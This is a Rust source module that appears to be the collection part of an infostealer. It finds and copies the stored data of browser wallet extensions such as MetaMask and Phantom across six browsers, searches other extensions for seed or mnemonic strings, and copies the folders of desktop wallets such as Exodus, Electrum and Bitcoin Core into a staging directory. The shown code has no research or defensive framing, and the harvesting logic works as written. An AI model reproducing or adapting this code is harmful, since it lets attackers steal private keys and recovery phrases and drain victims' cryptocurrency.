use std::fs;
use std::path::{Path, PathBuf};
use sha2::{Sha256, Digest};

pub fn collect(base: &PathBuf) -> String {
    let mut out = String::new();
    out.push_str(&collect_extension_wallets(base));
    out.push_str(&collect_desktop_wallets(base));
    out
}

fn collect_extension_wallets(base: &PathBuf) -> String {
    let mut out = String::new();
    let local = dirs::data_local_dir().unwrap_or_default();
    let roots = [
        local.join("Google").join("Chrome").join("User Data"),
        local.join("Microsoft").join("Edge").join("User Data"),
        local.join("BraveSoftware").join("Brave-Browser").join("User Data"),
        dirs::data_dir().unwrap_or_default().join("Opera Software").join("Opera Stable"),
        local.join("Vivaldi").join("User Data"),
        local.join("Yandex").join("YandexBrowser").join("User Data"),
    ];
    for root in roots {
        if !root.exists() { continue; }
        let ext_root = root.join("Default").join("Local Extension Settings");
        if ext_root.exists() {
            out.push_str(&scan_ext_dir(&ext_root, base));
        }
        if let Ok(rd) = fs::read_dir(&root) {
            for e in rd.flatten() {
                if e.path().is_dir() {
                    let ls = e.path().join("Local Extension Settings");
                    if ls.exists() && ls != ext_root {
                        out.push_str(&scan_ext_dir(&ls, base));
                    }
                }
            }
        }
    }
    out
}

fn scan_ext_dir(ext_root: &Path, base: &PathBuf) -> String {
    let mut out = String::new();
    let wallets = [
        ("nkbihfbeogaeaoehlefnkodbefgpgknn", "MetaMask"),
        ("bfnaelmomeimhlpmgjnjophhpkkoljpa", "Phantom"),
        ("acmacodkjbdgmoleebolmdjonilkdbch", "Rabby"),
        ("egjidjbpglichdcondbcbdnbeeppgdph", "Trust Wallet"),
        ("fhbohimaelbohpjbbldcngcnapndodjp", "Binance"),
        ("hnfanknocfeofbddgcijnmhnfnkdnaad", "Coinbase"),
        ("dlcobpjiigpikoobohmabehhmhfoodbb", "Keplr"),
        ("jiidiaalihmmhddjgbdlkdjdbmmkphnho", "Math Wallet"),
        ("jblndlipeogpafnldhgmapagcccfchpi", "Petra"),
        ("ojihehacnhmjghmkamfpmpijjgpbbacn", "Sui Wallet"),
        ("mcohilncbfahbmgdjkbpemcciiolgcge", "OKX"),
    ];

    for (id, name) in wallets {
        let ext_dir = ext_root.join(id);
        if !ext_dir.exists() { continue; }
        let dest = base.join(format!("wallet_{}_{}.ldb", name, unique_suffix(&ext_dir)));
        if copy_dir_recursive(&ext_dir, &dest).is_ok() {
            out.push_str(&format!("\n[wallet_ext] {name} ({id}) -> {}", dest.display()));
        }
    }

    if let Ok(rd) = fs::read_dir(ext_root) {
        for e in rd.flatten() {
            let p = e.path();
            if !p.is_dir() { continue; }
            let name = p.file_name().unwrap().to_string_lossy().to_string();
            if wallets.iter().any(|(id, _)| id == &name) { continue; }
            if has_wallet_signature(&p) {
                let dest = base.join(format!("wallet_unknown_{}.ldb", unique_suffix(&p)));
                if copy_dir_recursive(&p, &dest).is_ok() {
                    out.push_str(&format!("\n[wallet_ext?] {name} -> {}", dest.display()));
                }
            }
        }
    }
    out
}

fn has_wallet_signature(dir: &Path) -> bool {
    let targets = ["vault", "seed", "mnemonic", "keystore", "wallet"];
    if let Ok(rd) = fs::read_dir(dir) {
        for e in rd.flatten() {
            let p = e.path();
            if p.is_dir() {
                if has_wallet_signature(&p) { return true; }
            } else if let Ok(data) = fs::read(&p) {
                let lower: Vec<u8> = data.iter().take(4096).map(|b| b.to_ascii_lowercase()).collect();
                for t in targets {
                    if lower.windows(t.len()).any(|w| w == t.as_bytes()) { return true; }
                }
            }
        }
    }
    false
}

fn copy_dir_recursive(src: &Path, dst: &Path) -> std::io::Result<()> {
    fs::create_dir_all(dst)?;
    for e in fs::read_dir(src)?.flatten() {
        let p = e.path();
        let name = p.file_name().unwrap();
        let d = dst.join(name);
        if p.is_dir() { copy_dir_recursive(&p, &d)?; }
        else { fs::copy(&p, &d)?; }
    }
    Ok(())
}

fn collect_desktop_wallets(base: &PathBuf) -> String {
    let mut out = String::new();
    let roaming = dirs::data_dir().unwrap_or_default();
    let local = dirs::data_local_dir().unwrap_or_default();

    let desktop: &[(&str, &str, &[&str])] = &[
        ("Exodus", "exodus.wallet", &["exodus.wallet", "passphrase"]),
        ("Electrum", "Electrum", &["wallets", "config"]),
        ("Atomic", "atomic", &["Local Storage", "IndexedDB"]),
        ("Coinomi", "Coinomi", &["wallets"]),
        ("Monero", "Monero", &["wallets"]),
        ("Wasabi", "WalletWasabi", &["Wallets"]),
        ("Bitcoin Core", "Bitcoin", &["wallets"]),
        ("Litecoin Core", "Litecoin", &["wallets"]),
        ("Ethereum", "Ethereum", &["keystore"]),
        ("Binance", "Binance", &["appstore"]),
        ("Trust Wallet", "Trust Wallet", &[""]),
    ];

    for (name, sub, rel_paths) in desktop {
        let root = if roaming.join(sub).exists() { roaming.join(sub) } else { local.join(sub) };
        if !root.exists() { continue; }
        for rel in *rel_paths {
            let target = if rel.is_empty() { root.clone() } else { root.join(rel) };
            if target.exists() {
                let dest = base.join(format!(
                    "wallet_desktop_{}_{}",
                    name.replace(' ', "_"),
                    unique_suffix(&target)
                ));
                if copy_dir_recursive(&target, &dest).is_ok() {
                    out.push_str(&format!("\n[wallet_desktop] {name} ({rel}) -> {}", dest.display()));
                }
            }
        }
    }
    out
}

fn unique_suffix(p: &Path) -> String {
    let mut h = Sha256::new();
    h.update(p.to_string_lossy().as_bytes());
    format!("{:x}", h.finalize())[..8].to_string()
}
